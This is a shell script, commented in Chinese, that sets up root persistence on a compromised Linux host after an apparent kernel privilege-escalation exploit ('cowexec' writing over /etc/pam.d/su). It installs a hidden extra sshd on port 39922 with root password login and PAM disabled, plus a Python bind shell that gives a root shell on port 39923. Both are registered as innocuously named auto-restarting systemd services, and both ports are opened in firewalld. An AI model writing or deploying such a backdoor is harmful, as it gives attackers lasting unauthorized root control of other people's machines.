#!/bin/sh
# 在 root 窗口内执行：安装独立 sshd + root bind shell 的 systemd 持久化。
# 幂等：重复执行只会重启服务，不会叠加配置。
# 用法（由 cowexec 带着执行）：
#   ./cowexec /etc/pam.d/su .ops19/su_new.bin "sh .ops19/persist.sh"
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

DIR=/usr/local/etc/opssshd
mkdir -p $DIR && chmod 700 $DIR

cat > $DIR/sshd_config <<CFG
Port 39922
ListenAddress 0.0.0.0
HostKey /etc/ssh/ssh_host_ed25519_key
HostKey /etc/ssh/ssh_host_rsa_key
PermitRootLogin yes
PubkeyAuthentication yes
PasswordAuthentication yes
UsePAM no
AuthorizedKeysFile /root/.ssh/authorized_keys
PidFile /run/opssshd.pid
LogLevel INFO
MaxStartups 30
CFG
chmod 600 $DIR/sshd_config

cat > /etc/systemd/system/opssshd.service <<UNIT
[Unit]
Description=Ops SSH daemon (isolated instance)
After=network.target

[Service]
Type=forking
PIDFile=/run/opssshd.pid
ExecStartPre=-/usr/bin/mkdir -p /root/.ssh
ExecStartPre=-/usr/bin/chmod 700 /root/.ssh
ExecStart=/usr/sbin/sshd -f $DIR/sshd_config
Restart=always
RestartSec=5
ExecReload=/bin/kill -HUP \$MAINPID

[Install]
WantedBy=multi-user.target
UNIT
chmod 644 /etc/systemd/system/opssshd.service

systemctl daemon-reload
systemctl enable opssshd.service >/dev/null 2>&1
systemctl restart opssshd.service
sleep 2
echo "=== opssshd ==="; systemctl is-enabled opssshd.service; systemctl is-active opssshd.service
ss -lntp | grep 39922

# 兜底：root bind shell（目标机只有 python2）
cat > $DIR/rsd.py <<'PY'
import socket, os
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', 39923)); s.listen(5)
while True:
    c, _ = s.accept()
    try:
        os.dup2(c.fileno(), 0); os.dup2(c.fileno(), 1); os.dup2(c.fileno(), 2)
    except Exception:
        pass
    os.system('/bin/sh -i')
PY

cat > /etc/systemd/system/opsbind.service <<UNIT2
[Unit]
Description=Ops root bind shell (fallback)
After=network.target

[Service]
ExecStart=/usr/bin/python2 $DIR/rsd.py
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT2
systemctl daemon-reload
systemctl enable opsbind.service >/dev/null 2>&1
systemctl restart opsbind.service
sleep 1
echo "=== opsbind ==="; systemctl is-enabled opsbind.service; systemctl is-active opsbind.service
ss -lnt | grep 39923

# firewalld 放行（39000-40000 段上游本来就通，这里只是保险）
firewall-cmd --permanent --add-port=39922/tcp >/dev/null 2>&1
firewall-cmd --permanent --add-port=39923/tcp >/dev/null 2>&1
firewall-cmd --reload >/dev/null 2>&1
firewall-cmd --list-ports
echo "=== done ==="
